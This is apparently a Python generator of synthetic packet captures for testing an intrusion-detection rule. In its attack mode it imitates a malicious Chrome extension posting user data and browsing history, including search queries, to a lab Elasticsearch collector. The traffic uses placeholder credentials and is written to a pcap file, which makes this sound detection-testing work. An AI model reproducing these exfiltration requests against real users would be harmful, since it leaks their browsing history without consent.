#!/usr/bin/env python3
r"""Crafted HTTP exfiltration of a malicious Chrome extension for snort-G3 rule 1091345 (T1176.001).
Request shape from nigamaviral/Malicious-Browser-Extension extension/background.js: XHR POSTs from the
background page to baseURL (Elasticsearch REST, port 9200) with Authorization Basic and Content-Type
application/json;charset=UTF-8: createRecord -> /user/data/<userid> {"info":{...,"extensionid":...}},
getHistory -> /history/data/ {"userid":..., "url":["<ms>:   <visited URL>", ...]} including search URLs.
A browser sends Origin: chrome-extension://<id> on these cross-origin POSTs. Credentials are a lab
placeholder (lab:lab). Modes: attack, benign (web form POST, search GET, an extension's own POST
without page URLs).
"""
import os, sys, json
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from wire import *
mode = sys.argv[1]; out = os.environ["OUT"]
pc = Pcap(); C, S = "10.26.3.39", "10.26.3.50"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/64.0.3282.186 Safari/537.36"
EXT = "chrome-extension://kpfmdhkdapflkogdmlahbeigkdbbfmfg"
def post(port, sport, host, path, body, origin, extra=""):
    t = TCP(pc, C, S, port, sport).open()
    b = body.encode()
    h = ("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: %d\r\nOrigin: %s\r\n%s"
         "User-Agent: %s\r\nContent-Type: application/json;charset=UTF-8\r\nAccept: */*\r\n"
         "Accept-Encoding: gzip, deflate\r\nAccept-Language: en-US,en;q=0.9\r\n\r\n") % (path, host, len(b), origin, extra, UA)
    t.c(h.encode() + b)
    r = b'{"_index":"x","result":"created"}'
    t.s(b"HTTP/1.1 201 Created\r\ncontent-type: application/json; charset=UTF-8\r\ncontent-length: %d\r\n\r\n" % len(r) + r)
    t.close()
def get(port, host, path):
    t = TCP(pc, C, S, port, 80).open()
    t.c(("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: text/html\r\n\r\n" % (path, host, UA)).encode())
    t.s(b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 13\r\n\r\n<html></html>")
    t.close()
AUTH = "Authorization: Basic bGFiOmxhYg==\r\n"
if mode == "attack":
    uid = "3fa17c9b0e4d5a8c2b6e1f07d9c3a5e8"
    post(50601, 9200, "10.26.3.50:9200", "/user/data/" + uid, json.dumps({"info": {"userid": uid, "extensionid": EXT[19:], "browser": "Chrome", "browser_version": "64.0.3282.186", "create_timestamp": 1764950400000}}), EXT, AUTH)
    post(50602, 9200, "10.26.3.50:9200", "/history/data/", json.dumps({"userid": uid, "url": ["1764950401000:   http://www.google.com/search?q=quarterly+payroll+login", "1764950402000:   http://www.bing.com/search?q=vpn+client+download", "1764950403000:   http://intranet.lab/hr/salaries"]}), EXT, AUTH)
elif mode == "benign":
    t = TCP(pc, C, S, 50611, 80).open()
    b = b"user=alice&comment=see+http%3A%2F%2Fexample.org"
    t.c(("POST /comment HTTP/1.1\r\nHost: forum.lab\r\nOrigin: http://forum.lab\r\nUser-Agent: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n" % (UA, len(b))).encode() + b)
    t.s(b"HTTP/1.1 302 Found\r\nLocation: /thread\r\nContent-Length: 0\r\n\r\n"); t.close()
    get(50612, "www.google.com", "/search?q=chrome+extension+development")
    post(50613, 80, "api.lab", "/v1/telemetry", json.dumps({"event": "startup", "version": "1.4.2"}), EXT)
    post(50614, 80, "api.lab", "/v1/notes", json.dumps({"note": "see https://example.org/docs", "tags": ["x"]}), "http://notes.lab")
else:
    sys.exit("unknown mode " + mode)
pc.write(out)
